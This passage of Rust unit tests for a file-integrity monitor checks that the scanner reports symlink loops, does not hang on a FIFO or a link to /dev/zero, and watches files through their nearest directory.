        check_file(&wt, &keys, &mut st, &mut out);
        std::fs::remove_file(&keys).unwrap();
        std::os::unix::fs::symlink(&keys, &keys).unwrap();
        check_file(&wt, &keys, &mut st, &mut out);
        assert_eq!(out.len(), 1, "a link loop must not be silent");
        let _ = std::fs::remove_dir_all(&d);
    }

    /// Any user can replace a file they own (~/.ssh/authorized_keys) with a
    /// FIFO or a link to an endless device. The scan must not hang on it.
    #[cfg(unix)]
    #[test]
    fn hostile_files_never_block_the_scan() {
        let d = tmpdir("hostile");
        std::fs::create_dir_all(&d).unwrap();
        let fifo = d.join("fifo");
        let c = std::ffi::CString::new(fifo.to_string_lossy().as_bytes()).unwrap();
        // SAFETY: a valid NUL-terminated path in a directory this test owns.
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        let zero = d.join("zero");
        std::os::unix::fs::symlink("/dev/zero", &zero).unwrap();
        for f in [fifo, zero] {
            let (tx, rx) = std::sync::mpsc::channel();
            let p = f.clone();
            std::thread::spawn(move || tx.send(fingerprint(&p)));
            let got = rx.recv_timeout(std::time::Duration::from_secs(3));
            assert!(got.is_ok(), "scan hung on {}", f.display());
        }
        let _ = std::fs::remove_dir_all(&d);
    }
}

// The kernel watches are a Linux feature; Windows paths are not considered.
#[cfg(all(test, unix))]
mod watch_dir_tests {
    use super::*;

    #[test]
    fn files_are_watched_through_their_nearest_directory() {
        let d = std::env::temp_dir().join(format!("tripvex-wd-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(d.join("conf.d")).unwrap();
        std::fs::write(d.join("a.conf"), "x").unwrap();
        let watch = |p: &Path| Watch {
            path: p.to_string_lossy().into_owned(),
            rule: "fim.watched",
            severity: Severity::High,
            what: "t",
        };
        let fim = Fim {
            watches: vec![
                watch(&d.join("a.conf")),
                watch(&d.join("b.conf")),
                watch(&d.join("conf.d")),
                watch(&d.join("missing").join("deeper").join("key")),
            ],
            canaries: vec![],
            partly: RefCell::default(),
        };
        let got = fim.watch_dirs();
        let dir = got.iter().find(|(p, _)| p == &d).expect("parent watched");
        assert_eq!(
            dir.1.as_deref(),
            Some(&["a.conf".to_string(), "b.conf".into(), "missing".into()][..])
        );
        assert!(got
            .iter()
            .any(|(p, n)| p == &d.join("conf.d") && n.is_none()));
        let _ = std::fs::remove_dir_all(&d);
    }
}
